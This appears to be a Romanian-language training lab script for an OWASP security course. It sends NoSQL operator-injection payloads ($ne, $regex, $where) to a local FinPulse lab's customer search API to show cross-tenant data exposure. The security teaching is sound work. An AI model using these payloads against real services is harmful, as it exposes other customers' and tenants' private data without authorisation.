#!/usr/bin/env bash
# QualiAdept · Security Testing (OWASP) · Sesiunea 5 · NoSQL operator injection pe /customers/search
# ⚖️ Rulează DOAR pe laboratorul local FinPulse. BASE implicit: http://localhost:3000
# Payload-uri de DETECȚIE, non-distructive (fără DROP/UPDATE/DELETE); shell-ul din /exports este SIMULAT de laborator.
set -u
BASE="${BASE:-http://localhost:3000}"
HERE="$(cd "$(dirname "${BASH_SOURCE[0]}")" && pwd)"
[ -f "$HERE/../_lib.sh" ] && source "$HERE/../_lib.sh"
type login >/dev/null 2>&1 || login() { curl -s -X POST "$BASE/api/v1/auth/login" -H 'Content-Type: application/json' \
  -d "{\"email\":\"$1\",\"password\":\"$2\"}" | sed -n 's/.*"token":"\([^"]*\)".*/\1/p'; }
step() { printf 'qa@finpulse-lab:~$ %s\n' "$1"; eval "$1"; printf '\n'; }
type lab_reset >/dev/null 2>&1 && lab_reset
cd "$HERE"

step 'TOKEN=$(login alice@alpha.finpulse.test '\''Alpha#2026'\'')'
step 'F='\''if .error then {error, message} else {total, items: [.items[] | "\(.id) \(.tenantId) \(.email)"]} end'\'''
step 'curl -s -o /tmp/fp.json -w "HTTP %{http_code}\n" -X POST "$BASE/api/v1/customers/search" -H "Authorization: Bearer $TOKEN" -H '\''Content-Type: application/json'\'' -d '\''{"email":"billing@contoso.example"}'\'''
step 'jq "$F" /tmp/fp.json'
step 'curl -s -o /tmp/fp.json -w "HTTP %{http_code}\n" -X POST "$BASE/api/v1/customers/search" -H "Authorization: Bearer $TOKEN" -H '\''Content-Type: application/json'\'' -d '\''{"email":{"$ne":null}}'\'''
step 'jq "$F" /tmp/fp.json'
step 'curl -s -o /tmp/fp.json -w "HTTP %{http_code}\n" -X POST "$BASE/api/v1/customers/search" -H "Authorization: Bearer $TOKEN" -H '\''Content-Type: application/json'\'' -d '\''{"email":{"$regex":"^b"}}'\'''
step 'jq "$F" /tmp/fp.json'
step 'curl -s -o /tmp/fp.json -w "HTTP %{http_code}\n" -X POST "$BASE/api/v1/customers/search" -H "Authorization: Bearer $TOKEN" -H '\''Content-Type: application/json'\'' -d '\''{"tier":"gold"}'\'''
step 'jq "$F" /tmp/fp.json'
step 'curl -s -o /tmp/fp.json -w "HTTP %{http_code}\n" -X POST "$BASE/api/v1/customers/search" -H "Authorization: Bearer $TOKEN" -H '\''Content-Type: application/json'\'' -d '\''{"$where":"true"}'\'''
step 'jq "$F" /tmp/fp.json'
